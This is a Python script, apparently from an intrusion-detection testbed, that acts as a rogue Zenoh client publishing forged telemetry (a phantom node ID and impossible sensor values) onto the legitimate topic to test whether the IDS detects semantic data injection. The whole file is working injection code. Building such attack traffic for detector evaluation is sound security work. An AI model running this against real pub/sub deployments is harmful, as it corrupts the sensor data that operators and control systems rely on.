#!/usr/bin/env python3
# Rogue publisher ZENOH — ataque PROTOCOLO-SEMÂNTICO (data injection / topic poisoning).
# Conecta no zenohd como cliente NÃO-AUTORIZADO e injeta telemetria FORJADA na mesma
# keyexpr dos nós legítimos. O tráfego é Zenoh válido (não é flood), então detectar
# exige entender o pub/sub — caso difícil (e realista) para o IDS.
#
# Payload = MESMO layout do telemetry_t real (packed <IIQff> = node_id, seq, ts_us,
# temperatura, umidade), porém com valores absurdos / node_id fantasma => injeção.
#
# Requer zenoh-python (instalar offline no Orange). Rodado pelo orchestrator.py.
import argparse, struct, time, sys, os

# zenoh-python instalado SEM pip (wheel descompactado) — adiciona ao path.
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "pylibs"))

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--router", default="tcp/192.168.0.101:7447")
    ap.add_argument("--keyexpr", default="testbed/telemetry")
    ap.add_argument("--duration", type=float, default=60)
    ap.add_argument("--rate", type=float, default=10.0, help="publicações/s")
    ap.add_argument("--node-id", type=int, default=99, help="node_id forjado (fantasma)")
    a = ap.parse_args()
    try:
        import zenoh
    except ImportError:
        print("ERRO: zenoh-python não instalado no Orange", file=sys.stderr); sys.exit(3)

    conf = zenoh.Config()
    try:
        conf.insert_json5("mode", '"client"')
        conf.insert_json5("connect/endpoints", '["%s"]' % a.router)
    except Exception:
        # fallback p/ APIs mais novas/antigas
        conf.insert_json5("connect/endpoints", '["%s"]' % a.router)

    sess = zenoh.open(conf)
    pub = sess.declare_publisher(a.keyexpr)
    end = time.time() + max(a.duration, 1)
    period = 1.0 / a.rate if a.rate > 0 else 0.1
    seq = 0
    while time.time() < end:
        payload = struct.pack("<IIQff", a.node_id & 0xFFFFFFFF, seq & 0xFFFFFFFF,
                              int(time.time() * 1e6), 999.9, -50.0)  # valores impossíveis
        pub.put(payload)
        seq += 1
        time.sleep(period)
    try:
        pub.undeclare()
    except Exception:
        pass
    sess.close()
    print("rogue_zenoh: %d publicações forjadas em '%s'" % (seq, a.keyexpr))

if __name__ == "__main__":
    main()
